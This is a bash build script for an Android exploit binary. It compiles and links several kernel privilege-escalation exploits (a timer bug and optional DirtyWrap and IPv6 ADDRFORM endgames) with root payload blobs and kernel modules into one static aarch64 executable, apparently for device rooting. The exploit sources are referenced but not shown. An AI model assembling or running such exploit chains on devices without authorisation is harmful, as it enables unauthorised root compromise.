#!/usr/bin/env bash
# Build the exploit binary. The timer endgame (CVE-2026-98260) is built alone
# by default; --with-dirtywrap adds the DirtyWrap endgame (CVE-2026-145930) and
# --with-uar466 adds CVE-2026-143466, all into the same static aarch64 binary.
#
#   scripts/build-timer.sh [--with-dirtywrap|--without-dirtywrap]
#                          [--with-uar466|--without-uar466] [-o OUT]
#                          [extra clang flags]
#
# Flags match the release workflow exactly (-O2, function/data sections,
# --gc-sections, -g, -static, -pthread).  Any extra flags (for example the
# -fdebug-compilation-dir / -fdebug-prefix-map pair the CI passes) are applied
# to every compile, so the DWARF paths stay consistent.
set -euo pipefail

ROOT="$(cd "$(dirname "$0")/.." && pwd)"
NDK="${NDK:-${ANDROID_NDK_HOME:-/opt/android-sdk/ndk/29.0.14206865}}"
CC="$NDK/toolchains/llvm/prebuilt/linux-x86_64/bin/aarch64-linux-android21-clang"
OUT="$ROOT/timer"
WITH_DW=0
WITH_UAR=0
EXTRA=""

while [ $# -gt 0 ]; do
    case "$1" in
        --with-dirtywrap) WITH_DW=1; shift ;;
        --without-dirtywrap) WITH_DW=0; shift ;;
        --with-uar466) WITH_UAR=1; shift ;;
        --without-uar466) WITH_UAR=0; shift ;;
        -o) OUT="$2"; shift 2 ;;
        -*) EXTRA="$EXTRA $1"; shift ;;
        *) echo "unknown argument: $1" >&2; exit 2 ;;
    esac
done

case "$OUT" in
    /*) ;;
    *) OUT="$PWD/$OUT" ;;
esac

[ -x "$CC" ] || { echo "error: no clang at $CC (set NDK)" >&2; exit 1; }

WORK="$(mktemp -d)"
trap 'rm -rf "$WORK"' EXIT
cd "$WORK"

# The timer endgame. Renamed at compile time so dispatch.c owns main().
CFLAGS="-O2 -ffunction-sections -fdata-sections -g"
LDFLAGS="-O2 -static -pthread -Wl,--gc-sections"

# No ksud is embedded: the app stages the matching one itself, and the chain
# copies it from /data/local/tmp/w/ksud when it starts.
DW="$ROOT/p7a/dirtywrap"; SRC="$ROOT/p7a/dirtywrap/src"
if [ "$WITH_DW" = 1 ] && [ -d "$ROOT/p7a/dirtywrap/src" ]; then
    mkdir -p blobs ko
    cp "$DW"/blobs/netd_shell_payload_v2.bin blobs/netd_payload.bin
    cp "$DW"/blobs/splicehelper splicehelper
    cp "$DW"/blobs/dfroot-*.ko ko/
    # bootstrap is its own static binary (embedded with .incbin, then written
    # out at run time), not linked into this one.
    "$CC" -O2 -static -fno-stack-protector -fomit-frame-pointer \
        -Wl,-z,max-page-size=16384 $EXTRA -o blobs/bootstrap "$SRC/bootstrap.c"
    cp "$SRC"/*.c "$SRC"/*.S "$SRC"/*.inc "$SRC"/*.h .
    cp "$ROOT"/p7a/exploits.h .
    DW_SRCS="exp_dw.c elf_parser.c dw_netd_root_full.c dw_entry.c"
    DEFINE="-DTIMER_WITH_DIRTYWRAP"
else
    if [ "$WITH_DW" = 1 ]; then
        echo "note: p7a/dirtywrap/src is absent; building the timer endgame" \
             "only" >&2
    else
        echo "note: DirtyWrap is off by default; building the timer endgame" \
             "only (pass --with-dirtywrap to include it)" >&2
    fi
    DW_SRCS=""
    DEFINE=""
fi

# DirtyWrap objects keep the upstream flags: no stack protector, no frame
# pointer, and a 16 KiB max page size for the .incbin'd blobs.
if [ -n "$DW_SRCS" ]; then
    "$CC" -O2 -fno-stack-protector -fomit-frame-pointer -I. $EXTRA \
        -Dmain=exp_dw_main -c exp_dw.c -o exp_dw.o
    "$CC" -O2 -fno-stack-protector -fomit-frame-pointer -I. $EXTRA \
        -c elf_parser.c -o elf_parser.o
    "$CC" $EXTRA -c libcxx.S -o libcxx.o
    "$CC" -O2 -fno-stack-protector -fomit-frame-pointer -I. $EXTRA \
        -c dw_netd_root_full.c -o dw_netd_root.o
    "$CC" -O2 -fno-stack-protector -fomit-frame-pointer -I. $EXTRA \
        $DEFINE -c dw_entry.c -o dw_entry.o
    DW_OBJS="dw_netd_root.o dw_entry.o exp_dw.o elf_parser.o libcxx.o"
else
    DW_OBJS=""
fi

# CVE-2026-143466 (IPv6 ADDRFORM). One engine, one profile per build: every
# kernel constant the engine reads is a profile field, so this endgame is
# linked without any generated header.
UAR="$ROOT/p7a/uar466"
if [ "$WITH_UAR" = 1 ] && [ -d "$UAR/src" ]; then
    "$CC" $CFLAGS $EXTRA -I"$UAR" -I"$UAR/params" \
        -c "$UAR/src/uar_143466_lpe.c" -o "$WORK/uar466_engine.o"
    "$CC" $CFLAGS $EXTRA -I"$UAR" -I"$UAR/params" \
        -c "$UAR/params/uar466_params.c" -o "$WORK/uar466_params.o"
    "$CC" $CFLAGS $EXTRA -I"$UAR" -I"$UAR/params" -I"$ROOT/p7a" \
        -c "$UAR/uar466_endgame.c" -o "$WORK/uar466_endgame.o"
    # The entry compiles with the define so its own copy of the exploit list
    # names this endgame; dispatch.c is built later and sees it too.
    DEFINE="$DEFINE -DTIMER_WITH_UAR466"
    "$CC" $CFLAGS $EXTRA $DEFINE -I"$UAR" -I"$UAR/params" -I"$ROOT/p7a" \
        -c "$UAR/uar466_entry.c" -o "$WORK/uar466_entry.o"
    UAR_OBJS="$WORK/uar466_engine.o $WORK/uar466_params.o"
    UAR_OBJS="$UAR_OBJS $WORK/uar466_entry.o $WORK/uar466_endgame.o"
else
    if [ "$WITH_UAR" = 1 ]; then
        echo "note: p7a/uar466/src is absent; leaving it out" >&2
    else
        echo "note: CVE-2026-143466 is off by default; pass --with-uar466" \
             "to include it" >&2
    fi
    UAR_OBJS=""
fi

# The timer objects are compiled from the repo root with relative source
# paths, so DW_AT_name stays the "p7a/timer_p7a.c" the CI asset records.
(
    cd "$ROOT"
    "$CC" $CFLAGS $EXTRA $DEFINE -Dmain=timer_main \
        -c p7a/timer_p7a.c -o "$WORK/timer.o"
    "$CC" $CFLAGS $EXTRA $DEFINE -Ip7a \
        -c p7a/dispatch.c -o "$WORK/dispatch.o"
)

"$CC" $LDFLAGS $DEFINE -Wl,-z,max-page-size=16384 \
    -o "$OUT" "$WORK/timer.o" "$WORK/dispatch.o" $DW_OBJS $UAR_OBJS

# The DirtyWrap record geometry, relocation filter and ELF planner are pure
# logic, so they are checked on the host before the binary is called built.
# A host compiler is only needed for this step; without one it is skipped.
if [ -n "$DW_SRCS" ] && command -v cc >/dev/null 2>&1; then
    HOSTTEST="$WORK/dw_geometry_test"
    if cc -O1 -I "$ROOT/p7a/dirtywrap/src" -o "$HOSTTEST" \
          "$ROOT/p7a/dirtywrap/test/dw_geometry_test.c" \
          "$ROOT/p7a/dirtywrap/src/elf_parser.c"; then
        ( cd "$ROOT" && "$HOSTTEST" ) || {
            echo "error: DirtyWrap host test failed" >&2; exit 1; }
    else
        echo "warning: could not build the DirtyWrap host test" >&2
    fi
fi

echo "built: $OUT"
ls -l "$OUT"
strings "$OUT" | grep -E '^TIMER_EXPLOITS=|^TIMER_PROTOCOL=|^target=lynx$' | sort -u
